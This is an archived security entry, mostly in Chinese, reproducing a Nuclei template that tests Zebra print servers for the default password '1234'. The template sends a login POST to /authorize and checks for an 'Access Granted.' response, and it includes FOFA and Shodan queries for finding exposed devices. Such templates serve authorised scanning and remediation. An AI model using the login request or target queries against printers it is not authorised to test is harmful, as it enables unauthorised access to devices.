---
title: 'zebra-web-default-login: Zebra Print Server - Default Login'
cve: ''
severity: 高危
type: ''
vendor: zebra
product: print_server
published: '2026-11-29'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/zebra/zebra-web-default-login.yaml
biupoc_url: https://poc.biu.life/ti/FjfdjqojYsrcU6uR56J4HTVFq2GfZgf-xpzKp8si7qXvT-Xkqjman6i0H6YPvTbNHaOWzm3sSeWTJ6fFeHj83yWI1OMWdXweQxws
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/zebra/zebra-web-default-login.yaml
---

# zebra-web-default-login: Zebra Print Server - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FjfdjqojYsrcU6uR56J4HTVFq2GfZgf-xpzKp8si7qXvT-Xkqjman6i0H6YPvTbNHaOWzm3sSeWTJ6fFeHj83yWI1OMWdXweQxws) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：print_server
- **收录日期**：2026-11-29
- **PoC 状态**：Public

## 描述

Zebra printer web interfaces may retain the default password 1234 for access to protected printer functions. This template submits the password to the authorization endpoint and checks for an access-granted response.

## PoC

```yaml
id: zebra-web-default-login

info:
  name: Zebra Print Server - Default Login
  author: mr-pmillz
  severity: high
  description: |
    Zebra printer web interfaces may retain the default password 1234 for access to protected printer functions. This template submits the password to the authorization endpoint and checks for an access-granted response.
  impact: |
    An attacker can access protected printer functions and configuration settings.
  remediation: |
    Change the print server's default password and restrict access to its web interface to trusted management hosts.
  reference:
    - https://supportcommunity.zebra.com/s/article/Changing-the-Print-Server-s-Password?language=en_US
    - https://docs.zebra.com/us/en/printers/desktop/bm-zd620-and-zd420-desktop-printers-user-guide-ditamap/c-zd620-420-setup/t-zd620-zd420-ug-connecting-your-printer-to-a-computer/r-zd620-420-ethernet-lan-rj-45/r-zd200t-ug-print-server-user-id-and-password-defaults.html
  classification:
    cwe-id: CWE-1393
  metadata:
    verified: true
    max-request: 1
    vendor: zebra
    product: print_server
    fofa-query: 'body="Zebra Technologies"'
    shodan-query: 'http.html:"Zebra Technologies"'
  tags: default-login,zebra,printer

variables:
  password: "1234"

http:
  - raw:
      - |
        POST /authorize HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        0={{url_encode(password)}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Access Granted."

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100abf0a1878ca74bfda751272949522680c93e94748f288150312719fea28a722d022100be7d0996954f5b5f15d1bc46b1c8f56ef4e15ca280ccaf2ff746541dc118144f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_zebra-web-default-login-zebra-print-server-default-login.yaml`](../../pocs/2026/2026_zebra-web-default-login-zebra-print-server-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/zebra/zebra-web-default-login.yaml
